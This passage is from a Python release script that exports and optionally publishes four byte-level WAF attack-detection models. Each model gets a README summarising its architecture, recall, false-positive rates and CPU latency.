    out_dir.mkdir(parents=True, exist_ok=True)

    data_meta = json.loads((SHARED_DATA / "data.json").read_text("utf-8"))
    final_report = json.loads((REPO_ROOT / "reports/waf_attack_final_v1.json").read_text("utf-8"))
    ref_sel = Referee(confirm=False)
    ref_cnf = Referee(confirm=True)

    print("[1/4] Exporting waf-attack-transformer (former k2_splicehard)...", flush=True)
    t_cfg = export_small_family(
        release_dir=out_dir,
        folder_name="waf-attack-transformer",
        former_name="k2_splicehard",
        family="byte_ngram_transformer",
        src_run_dir=WORK / "transformer/runs/k2_splicehard",
        champion_json=REPO_ROOT / "experiments/transformer/champion.json",
        recipe_cls=TransformerRecipe,
        final_report=final_report,
        final_key="k2_splicehard",
        cpu_key="k2_splicehard",
        data_meta=data_meta,
        ref_sel=ref_sel,
        ref_cnf=ref_cnf,
        summary_blurb="Overall champion: byte 2-5-gram patch encoder + 1D convolution layer + 4-head RoPE attention layer.",
        readme_body="""# `waf-attack-transformer`

Overall winner across all WaFi WAF attack model families. Replaces the internal experiment name **`k2_splicehard`**.

- **Architecture:** 65,536×32 hashed byte 2–5-gram patch table (8-byte patches, 512-byte windows / 256 overlap, shape folding) + Layer 1 dilated Conv1D + Layer 2 4-head RoPE self-attention + bag-of-ngrams skip head (2.27M parameters, 8.67 MiB FP32).
- **Untouched confirmation half (3-seed mean):** **91.84** capped score · **95.9% / 98.5%** 13-class macro recall (`0.1%` / `0.5%` FPR) · **0.21% / 0.45%** actual FPR when applying selection-half thresholds.
- **Unseen sources (18 held-out sources):** **87.5% / 91.5%** macro recall · **30.8%** long-attack (>512 B) miss rate.
- **Padding resilience:** **95.0%** worst-case recall across 6 padding styles (1–8 KiB).
- **Single-thread PyTorch CPU latency:** P50 **2.87 ms**, P95 **11.89 ms**, P99 **25.82 ms** per request.

## Files

- `model.safetensors`: primary checkpoint (`seed1`, highest selection score, FP32)
- `model_seed2.safetensors`, `model_seed3.safetensors`: seeds 2 and 3 (for 3-seed reproduction or ensembling)
- `config.json`: full architecture recipe, 13 attack class names, selection-half calibrated thresholds, and metrics

See [`docs/06-transformer-path.md`](https://github.com/huangyingting/wafi-models/blob/main/docs/06-transformer-path.md) for full details and training scripts (`experiments/transformer/`).
""",
    )

    print("[2/4] Exporting waf-attack-cnn (former u1_k2data)...", flush=True)
    c_cfg = export_small_family(
        release_dir=out_dir,
        folder_name="waf-attack-cnn",
        former_name="u1_k2data",
        family="byte_ngram_cnn",
        src_run_dir=WORK / "cnn/runs/u1_k2data",
        champion_json=REPO_ROOT / "experiments/cnn/champion.json",
        recipe_cls=CnnRecipe,
        final_report=final_report,
        final_key="cnn:u1_k2data",
        cpu_key="u1_k2data",
        data_meta=data_meta,
        ref_sel=ref_sel,
        ref_cnf=ref_cnf,
        summary_blurb="Byte 2-5-gram patch encoder + 3-layer dilated 1D CNN with pooled, per-patch local, and bag-of-ngrams heads.",
        readme_body="""# `waf-attack-cnn`

Champion of WaFi's byte-level 1D CNN path. Replaces the internal experiment name **`u1_k2data`**.

- **Architecture:** 65,536×32 hashed byte 2–5-gram patch table (8-byte patches, 512-byte windows / 256 overlap, shape folding) + 3 dilated Conv1D residual blocks (dilations 1, 2, 4) + pooled, local-patch, and bag-of-ngrams heads (2.34M parameters, 8.92 MiB FP32).
- **Untouched confirmation half (3-seed mean):** **86.79** capped score · **88.9% / 98.0%** 13-class macro recall (`0.1%` / `0.5%` FPR).
- **Unseen sources (18 held-out sources):** **86.1% / 88.8%** macro recall · **36.0%** long-attack (>512 B) miss rate.
- **Padding resilience:** **91.4%** worst-case recall across 6 padding styles (1–8 KiB).
- **Single-thread PyTorch CPU latency:** P50 **2.77 ms**, P95 **12.12 ms**, P99 **23.43 ms** per request.

## Files

- `model.safetensors`: primary checkpoint (`seed1`, FP32)
- `model_seed2.safetensors`, `model_seed3.safetensors`: seeds 2 and 3
- `config.json`: full architecture recipe, 13 attack class names, selection-half calibrated thresholds, and metrics

See [`docs/05-cnn-path.md`](https://github.com/huangyingting/wafi-models/blob/main/docs/05-cnn-path.md) for full details and training scripts (`experiments/cnn/`).
""",
    )

    print("[3/4] Exporting waf-attack-student (former t2_pad3)...", flush=True)
    s_cfg = export_small_family(
        release_dir=out_dir,
        folder_name="waf-attack-student",
        former_name="t2_pad3",
        family="hashed_ngram_mlp_student",
        src_run_dir=WORK / "student/runs/t2_pad3",
        champion_json=REPO_ROOT / "experiments/student/champion.json",
        recipe_cls=Recipe,
        final_report=final_report,
        final_key="student:t2_pad3",
        cpu_key="t2_pad3",
        data_meta=data_meta,
        ref_sel=ref_sel,
        ref_cnf=ref_cnf,
        summary_blurb="Fastest CPU candidate: hashed byte 2-5-gram EmbeddingBag (sum+max) + 96-d SiLU MLP with linear skip.",
        readme_body="""# `waf-attack-student`

Fastest CPU champion across WaFi's WAF attack models (~3× lower latency than CNN/Transformer). Replaces the internal experiment name **`t2_pad3`**.

- **Architecture:** 65,536×64 hashed byte 2–5-gram EmbeddingBag (sum/√N + max pooling over 512-byte windows / 256 overlap) + 96-hidden SiLU MLP + linear skip connection (4.21M parameters, 16.06 MiB FP32).
- **Untouched confirmation half (3-seed mean):** **87.31** capped score · **90.3% / 96.3%** 13-class macro recall (`0.1%` / `0.5%` FPR).
- **Unseen sources (18 held-out sources):** **82.7% / 88.0%** macro recall · **49.9%** long-attack (>512 B) miss rate.
- **Padding resilience:** **76.5%** worst-case recall across 6 padding styles (1–8 KiB).
- **Single-thread PyTorch CPU latency:** P50 **0.86 ms**, P95 **3.45 ms**, P99 **6.63 ms** per request (lowest long-field benign FPR: 0.041% / 0.067%).

## Files

- `model.safetensors`: primary checkpoint (`seed1`, FP32)
- `model_seed2.safetensors`, `model_seed3.safetensors`: seeds 2 and 3
- `config.json`: full architecture recipe, 13 attack class names, selection-half calibrated thresholds, and metrics

See [`docs/04-student-path.md`](https://github.com/huangyingting/wafi-models/blob/main/docs/04-student-path.md) for full details and training scripts (`experiments/student/`).
""",
    )

    print("[4/4] Exporting waf-attack-deberta-v3-xsmall (former deberta_pad)...", flush=True)
    d_cfg = export_deberta_xsmall(
        release_dir=out_dir,
        final_report=final_report,
        data_meta=data_meta,
        ref_sel=ref_sel,
        ref_cnf=ref_cnf,
    )

    (out_dir / "README.md").write_text(build_root_readme(t_cfg, c_cfg, s_cfg, d_cfg).strip() + "\n", encoding="utf-8")
    write_sha256sums(out_dir)

    print("\nAll 4 models exported and verified bit-for-bit in:", out_dir)
    for p in sorted(out_dir.rglob("*")):
        if p.is_file():
            sz = p.stat().st_size / (1 << 20)
            print(f"  {p.relative_to(out_dir).as_posix():55s} {sz:7.2f} MiB")

    if args.publish:
        from huggingface_hub import HfApi

        api = HfApi()
        api.create_repo(repo_id=args.repo_id, repo_type="model", private=not args.public, exist_ok=True)
        api.upload_folder(
            folder_path=str(out_dir),
            repo_id=args.repo_id,
            repo_type="model",
            commit_message=args.message,
        )
        info = api.model_info(args.repo_id)
        print(f"\nPublished to https://huggingface.co/{args.repo_id} (private={info.private}, sha={info.sha})")

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
